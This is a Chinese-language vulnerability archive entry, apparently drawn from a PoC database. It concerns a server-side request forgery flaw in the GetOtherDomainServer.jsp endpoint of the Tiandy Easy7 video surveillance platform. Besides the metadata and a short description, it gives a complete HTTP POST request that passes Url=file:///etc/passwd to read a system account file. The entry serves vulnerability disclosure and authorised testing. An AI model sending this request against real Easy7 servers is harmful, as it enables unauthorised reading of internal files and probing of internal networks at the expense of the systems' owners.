---
title: 天地伟业Easy7 /Easy7/apps/WebService/GetOtherDomainServer.jsp 服务器端请求伪造漏洞
cve: ''
severity: 高危
type: 服务器端请求伪造
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/2nGaj4PCnSwkMSkjtU7xR3p7kmFKCu7-1uGp7V2rI-BPnUcc6VGi5pnOuLeznbAk5AR_WfEtKPWYtvjW7p7hpGAD16yKFBhbXRpLXOMluFqCfAjFtxMURCudjdE0RUASQNl54-Mrm49GVU49i-OlNWdDapwrd5c
references:
- https://mrxn.net/jswz/easy7-apps-WebService-GetOtherDomainServer-SSRF.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/1
- https://mrxn.net/tag/SSRF
---

# 天地伟业Easy7 /Easy7/apps/WebService/GetOtherDomainServer.jsp 服务器端请求伪造漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2nGaj4PCnSwkMSkjtU7xR3p7kmFKCu7-1uGp7V2rI-BPnUcc6VGi5pnOuLeznbAk5AR_WfEtKPWYtvjW7p7hpGAD16yKFBhbXRpLXOMluFqCfAjFtxMURCudjdE0RUASQNl54-Mrm49GVU49i-OlNWdDapwrd5c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：服务器端请求伪造
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

天地伟业Easy7是天地伟业技术有限公司推出的智能视频监控管理平台,广泛应用于安防监控、智慧城市、交通管理等领域,提供视频预览、录像回放、设备管理等功能。该系统采用J2EE架构,提供Web化管理界面,支持多用户并发访问和分布式部署。天地伟业Easy7的 /Easy7/apps/WebService/GetOtherDomainServer.jsp 接口存在SSRF漏洞,攻击者可通过构造恶意Url参数请求内网资源,探测内网服务,窃取敏感信息,造成严重安全风险。

## PoC

```http
POST /Easy7/apps/WebService/GetOtherDomainServer.jsp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 22
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/34.0.1866.237 Safari/537.36
Connection: close
Accept-Encoding: gzip

Url=file:///etc/passwd
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-apps-webservice-getotherdomainserver-jsp-服务器端请求伪造漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-apps-webservice-getotherdomainserver-jsp-服务器端请求伪造漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-apps-WebService-GetOtherDomainServer-SSRF.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/1
- https://mrxn.net/tag/SSRF
